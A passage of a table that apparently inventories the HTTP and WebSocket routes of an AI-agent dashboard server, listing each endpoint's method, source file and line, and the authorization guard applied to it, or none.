| POST | `/api/settings/validate-api-key` | `src/dashboard/server/routes/settings.ts:492` | none |
| GET | `/api/settings/conversation-search/status` | `src/dashboard/server/routes/settings.ts:704` | none |
| PUT | `/api/settings` | `src/dashboard/server/routes/settings.ts:719` | none |
| PUT | `/api/settings/ui-theme` | `src/dashboard/server/routes/settings.ts:751` | none |
| PUT | `/api/settings/design-language` | `src/dashboard/server/routes/settings.ts:777` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/settings/openrouter/models` | `src/dashboard/server/routes/settings.ts:799` | none |
| PUT | `/api/settings/openrouter/favorites` | `src/dashboard/server/routes/settings.ts:812` | none |
| PUT | `/api/settings/openrouter/api-key` | `src/dashboard/server/routes/settings.ts:837` | none |
| POST | `/api/settings/openrouter/test-key` | `src/dashboard/server/routes/settings.ts:865` | none |
| GET | `/api/settings/harness-policy` | `src/dashboard/server/routes/settings.ts:886` | delegate(request) |
| GET | `/api/settings/provider-env-conflicts` | `src/dashboard/server/routes/settings.ts:913` | delegate(request) |
| GET | `/api/shares` | `src/dashboard/server/routes/shares.ts:148` | rejectUnauthorizedDashboardRequest |
| POST | `/api/shares` | `src/dashboard/server/routes/shares.ts:159` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/shares/:code/commands` | `src/dashboard/server/routes/shares.ts:171` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/shares/:code/prompts` | `src/dashboard/server/routes/shares.ts:184` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/shares/:code` | `src/dashboard/server/routes/shares.ts:197` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/shutdown` | `src/dashboard/server/routes/shutdown.ts:92` | none |
| GET | `/api/shutdown/preview` | `src/dashboard/server/routes/shutdown.ts:98` | none |
| POST | `/api/shutdown` | `src/dashboard/server/routes/shutdown.ts:104` | none |
| POST | `/api/shutdown/cancel` | `src/dashboard/server/routes/shutdown.ts:129` | none |
| POST | `/api/shutdown/force-stop` | `src/dashboard/server/routes/shutdown.ts:147` | none |
| POST | `/api/shutdown/force-all` | `src/dashboard/server/routes/shutdown.ts:164` | none |
| GET | `/api/specialists` | `src/dashboard/server/routes/specialists/legacy-routes.ts:48` | none |
| POST | `/api/specialists/reset-all` | `src/dashboard/server/routes/specialists/legacy-routes.ts:70` | none |
| POST | `/api/specialists/done` | `src/dashboard/server/routes/specialists/legacy-routes.ts:116` | delegate(request) |
| GET | `/api/specialists/projects` | `src/dashboard/server/routes/specialists/legacy-routes.ts:459` | none |
| POST | `/api/specialists/:name/wake` | `src/dashboard/server/routes/specialists/legacy-routes.ts:472` | none |
| POST | `/api/specialists/:name/reset` | `src/dashboard/server/routes/specialists/legacy-routes.ts:487` | none |
| POST | `/api/specialists/:name/init` | `src/dashboard/server/routes/specialists/legacy-routes.ts:502` | none |
| POST | `/api/specialists/:name/report-status` | `src/dashboard/server/routes/specialists/legacy-routes.ts:517` | none |
| GET | `/api/specialists/:name/cost` | `src/dashboard/server/routes/specialists/legacy-routes.ts:584` | none |
| POST | `/api/specialists/:name/auto-complete` | `src/dashboard/server/routes/specialists/legacy-routes.ts:594` | delegate(request) |
| GET | `/api/specialists/:project/:issueId/:type/status` | `src/dashboard/server/routes/specialists/project-routes.ts:40` | none |
| POST | `/api/specialists/:project/:issueId/:type/kill` | `src/dashboard/server/routes/specialists/project-routes.ts:62` | none |
| POST | `/api/specialists/:project/:type/runs/:runId/terminate` | `src/dashboard/server/routes/specialists/project-routes.ts:117` | none |
| POST | `/api/specialists/:project/:type/complete` | `src/dashboard/server/routes/specialists/project-routes.ts:140` | none |
| POST | `/api/specialists/projects/:project/:name/reset-session` | `src/dashboard/server/routes/specialists/project-routes.ts:178` | none |
| POST | `/api/specialists/:project/:issueId/review/restart` | `src/dashboard/server/routes/specialists/project-routes.ts:198` | delegate(request) |
| POST | `/api/specialists/:project/:issueId/reviewer/:role/restart` | `src/dashboard/server/routes/specialists/project-routes.ts:336` | none |
| GET | `/api/models/resolve` | `src/dashboard/server/routes/specialists/project-routes.ts:401` | none |
| GET | `/api/tailscale/status` | `src/dashboard/server/routes/tailscale.ts:62` | rejectUnauthorizedDashboardRequest |
| GET | `/api/tailscale/peers` | `src/dashboard/server/routes/tailscale.ts:86` | rejectUnauthorizedDashboardRequest |
| POST | `/api/tailscale/userspace` | `src/dashboard/server/routes/tailscale.ts:122` | rejectTailscaleWrite |
| POST | `/api/tailscale/login` | `src/dashboard/server/routes/tailscale.ts:151` | rejectTailscaleWrite |
| POST | `/api/tailscale/serve` | `src/dashboard/server/routes/tailscale.ts:176` | rejectTailscaleWrite |
| GET | `/api/telemetry/client-config` | `src/dashboard/server/routes/telemetry-client-config.ts:11` | none |
| POST | `/api/terminals` | `src/dashboard/server/routes/terminals.ts:95` | delegate(request) |
| DELETE | `/api/terminals/:name` | `src/dashboard/server/routes/terminals.ts:132` | delegate(request) |
| GET | `/api/issues/:id/test-removal-waiver` | `src/dashboard/server/routes/test-removal-waiver.ts:32` | none |
| POST | `/api/issues/:id/test-removal-waiver` | `src/dashboard/server/routes/test-removal-waiver.ts:59` | validateOrigin |
| POST | `/hooks/:id/:secret` | `src/dashboard/server/routes/trigger-hooks.ts:131` | delegate(request) |
| GET | `/api/triggers` | `src/dashboard/server/routes/triggers.ts:60` | rejectUnauthorizedDashboardRequest |
| POST | `/api/triggers` | `src/dashboard/server/routes/triggers.ts:120` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/triggers/:id` | `src/dashboard/server/routes/triggers.ts:134` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/triggers/:id/signing-secret` | `src/dashboard/server/routes/triggers.ts:154` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/tts/health` | `src/dashboard/server/routes/tts.ts:348` | none |
| POST | `/api/tts/start` | `src/dashboard/server/routes/tts.ts:356` | delegate(request) |
| GET | `/api/tts/voices` | `src/dashboard/server/routes/tts.ts:369` | none |
| POST | `/api/tts/voices` | `src/dashboard/server/routes/tts.ts:377` | delegate(request) |
| DELETE | `/api/tts/voices` | `src/dashboard/server/routes/tts.ts:400` | delegate(request) |
| DELETE | `/api/tts/voices/:id` | `src/dashboard/server/routes/tts.ts:413` | delegate(request) |
| POST | `/api/tts/speak` | `src/dashboard/server/routes/tts.ts:429` | delegate(request) |
| POST | `/api/tts/extract-embedding` | `src/dashboard/server/routes/tts.ts:452` | delegate(request) |
| POST | `/api/ui/open` | `src/dashboard/server/routes/ui-open.ts:129` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/vault/status` | `src/dashboard/server/routes/vault.ts:70` | rejectUnauthorizedDashboardRequest |
| GET | `/api/vault/eviction-batch` | `src/dashboard/server/routes/vault.ts:81` | rejectUnauthorizedDashboardRequest |
| POST | `/api/vault/eviction-batch/confirm` | `src/dashboard/server/routes/vault.ts:92` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/vault/eviction-batch/decline` | `src/dashboard/server/routes/vault.ts:114` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/vault/eviction-batch/clear` | `src/dashboard/server/routes/vault.ts:129` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/vault/eviction-batch/reoffer` | `src/dashboard/server/routes/vault.ts:140` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/vault/sessions/:vaultId/continue-preview` | `src/dashboard/server/routes/vault.ts:163` | rejectUnauthorizedDashboardRequest |
| POST | `/api/vault/sessions/:vaultId/continue` | `src/dashboard/server/routes/vault.ts:179` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/vault/setup` | `src/dashboard/server/routes/vault.ts:269` | none |
| POST | `/api/vault/join` | `src/dashboard/server/routes/vault.ts:282` | none |
| POST | `/api/vault/sync` | `src/dashboard/server/routes/vault.ts:295` | none |
| POST | `/api/vault/sessions/by-conversation/:name/settle` | `src/dashboard/server/routes/vault.ts:310` | none |
| GET | `/api/velocity` | `src/dashboard/server/routes/velocity.ts:112` | none |
| GET | `/api/versions/self` | `src/dashboard/server/routes/versions-self.ts:60` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/voice/settings` | `src/dashboard/server/routes/voice.ts:161` | requireTrustedOrigin |
| PUT | `/api/voice/settings` | `src/dashboard/server/routes/voice.ts:172` | requireTrustedOrigin |
| POST | `/api/webhooks/github` | `src/dashboard/server/routes/webhooks.ts:189` | none |
| POST | `/api/workers/register` | `src/dashboard/server/routes/workers-register.ts:32` | delegate(request) |
| POST | `/api/workers` | `src/dashboard/server/routes/workers.ts:95` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/workers/:id/status` | `src/dashboard/server/routes/workers.ts:183` | delegate(request) |
| POST | `/api/workers/:id/stop` | `src/dashboard/server/routes/workers.ts:195` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/workspace-registry` | `src/dashboard/server/routes/workspace-registry.ts:167` | delegate(request) |
| GET | `/api/workspace-registry/project-targets` | `src/dashboard/server/routes/workspace-registry.ts:238` | delegate(request) |
| POST | `/api/workspace-registry/resolve` | `src/dashboard/server/routes/workspace-registry.ts:266` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry` | `src/dashboard/server/routes/workspace-registry.ts:282` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/relocate` | `src/dashboard/server/routes/workspace-registry.ts:313` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/workspace-registry/:id` | `src/dashboard/server/routes/workspace-registry.ts:341` | rejectUnauthorizedDashboardRequest |
| GET | `/api/workspace-registry/:id/memory` | `src/dashboard/server/routes/workspace-registry.ts:375` | delegate(request) |
| GET | `/api/workspace-registry/:id/git` | `src/dashboard/server/routes/workspace-registry.ts:477` | rejectUnauthorizedDashboardRequest |
| POST | `/api/workspace-registry/:id/pull` | `src/dashboard/server/routes/workspace-registry.ts:498` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/workspace-registry/:id/run-command` | `src/dashboard/server/routes/workspace-registry.ts:585` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/run` | `src/dashboard/server/routes/workspace-registry.ts:620` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/open` | `src/dashboard/server/routes/workspace-registry.ts:660` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/activate` | `src/dashboard/server/routes/workspace-registry.ts:701` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/archive` | `src/dashboard/server/routes/workspace-registry.ts:717` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspace-registry/:id/favorite` | `src/dashboard/server/routes/workspace-registry.ts:736` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/workspace-registry/:id/layout` | `src/dashboard/server/routes/workspace-registry.ts:756` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspaces/:issueId/wake` | `src/dashboard/server/routes/workspace-wake.ts:511` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/workspaces/:issueId/containerize` | `src/dashboard/server/routes/workspaces/container-ops.ts:69` | none |
| POST | `/api/workspaces/:issueId/containers/:containerName/:action` | `src/dashboard/server/routes/workspaces/container-ops.ts:226` | none |
| POST | `/api/workspaces/:issueId/memory-summary` | `src/dashboard/server/routes/workspaces/container-ops.ts:417` | requireTrustedMutationOrigin |
| POST | `/api/workspaces/:issueId/refresh-db` | `src/dashboard/server/routes/workspaces/container-ops.ts:443` | none |
| POST | `/api/internal/pipeline/notify` | `src/dashboard/server/routes/workspaces/internal-pipeline-notify.ts:42` | none |
| POST | `/api/issues/:issueId/sync-main` | `src/dashboard/server/routes/workspaces/merge-ops.ts:183` | delegate(request) |
| POST | `/api/issues/:issueId/merge` | `src/dashboard/server/routes/workspaces/merge-ops.ts:1205` | none |
| POST | `/api/issues/:issueId/forge-approve` | `src/dashboard/server/routes/workspaces/merge-ops.ts:1237` | none |
| POST | `/api/issues/:issueId/forge-merge` | `src/dashboard/server/routes/workspaces/merge-ops.ts:1341` | none |
| POST | `/api/issues/:issueId/approve` | `src/dashboard/server/routes/workspaces/merge-ops.ts:1463` | none |
| GET | `/api/merge-queue` | `src/dashboard/server/routes/workspaces/merge-ops.ts:1744` | none |
| POST | `/api/review/:issueId/purge` | `src/dashboard/server/routes/workspaces/review-control.ts:97` | none |
| POST | `/api/review/:issueId/abort` | `src/dashboard/server/routes/workspaces/review-control.ts:136` | none |
| DELETE | `/api/review/:issueId/pending` | `src/dashboard/server/routes/workspaces/review-control.ts:191` | none |
| POST | `/api/review/:issueId/trigger` | `src/dashboard/server/routes/workspaces/review-pipeline.ts:348` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/review/:issueId/request` | `src/dashboard/server/routes/workspaces/review-pipeline.ts:735` | delegate(request) |
| GET | `/api/workspaces/:issueId/release` | `src/dashboard/server/routes/workspaces/review-pipeline.ts:972` | none |
| GET | `/api/workspaces/:issueId/stashes` | `src/dashboard/server/routes/workspaces/stash-clean.ts:97` | none |
| POST | `/api/workspaces/:issueId/stashes/:stashRef/recover` | `src/dashboard/server/routes/workspaces/stash-clean.ts:128` | requireTrustedMutationOrigin |
| DELETE | `/api/workspaces/:issueId/stashes/:stashRef` | `src/dashboard/server/routes/workspaces/stash-clean.ts:167` | requireTrustedMutationOrigin |
| GET | `/api/workspaces/:issueId/clean/preview` | `src/dashboard/server/routes/workspaces/stash-clean.ts:199` | none |
| POST | `/api/workspaces/:issueId/clean` | `src/dashboard/server/routes/workspaces/stash-clean.ts:373` | none |
| POST | `/api/workspaces/:issueId/stack/:action` | `src/dashboard/server/routes/workspaces/uat-stack-actions.ts:222` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/workspaces/:issueId/stack-logs` | `src/dashboard/server/routes/workspaces/uat-stack-actions.ts:282` | rejectUnauthorizedDashboardRequest |
| GET | `/api/workspaces/:issueId/state-dir` | `src/dashboard/server/routes/workspaces/uat-stack-actions.ts:334` | rejectUnauthorizedDashboardRequest |
| POST | `/api/workspaces/:issueId/reap` | `src/dashboard/server/routes/workspaces/uat-stack-actions.ts:357` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/workspace-stack-health` | `src/dashboard/server/routes/workspaces/workspace-data.ts:350` | delegate(request) |
| GET | `/api/workspaces/:issueId` | `src/dashboard/server/routes/workspaces/workspace-data.ts:461` | none |
| POST | `/api/workspaces` | `src/dashboard/server/routes/workspaces/workspace-data.ts:751` | none |
| GET | `/api/workspaces/:issueId/plan` | `src/dashboard/server/routes/workspaces/workspace-data.ts:777` | none |
| GET | `/api/workspaces/:issueId/uat-context` | `src/dashboard/server/routes/workspaces/workspace-data.ts:801` | none |
| PATCH | `/api/workspaces/:issueId/plan/inspection-policy` | `src/dashboard/server/routes/workspaces/workspace-data.ts:836` | requireTrustedMutationOrigin |
| POST | `/api/workspaces/:issueId/rebuild-stack` | `src/dashboard/server/routes/workspaces.ts:884` | none |
| POST | `/api/workspaces/:issueId/rebuild-and-start` | `src/dashboard/server/routes/workspaces.ts:909` | delegate(request) |
| GET | `/api/workspaces/:issueId/state-md` | `src/dashboard/server/routes/workspaces.ts:947` | none |
| POST | `/api/issues/:issueId/start` | `src/dashboard/server/routes/workspaces.ts:973` | none |
| POST | `/api/workspaces/:issueId/refresh-token` | `src/dashboard/server/routes/workspaces.ts:1283` | none |
| GET | `/api/health` | `src/dashboard/server/server.ts:258` | none |
| GET | `*` | `src/dashboard/server/server.ts:268` | delegate(request) |
| GET | `/ws/rpc` | `src/dashboard/server/ws-rpc.ts:1128` | authorizeRpcUpgrade |
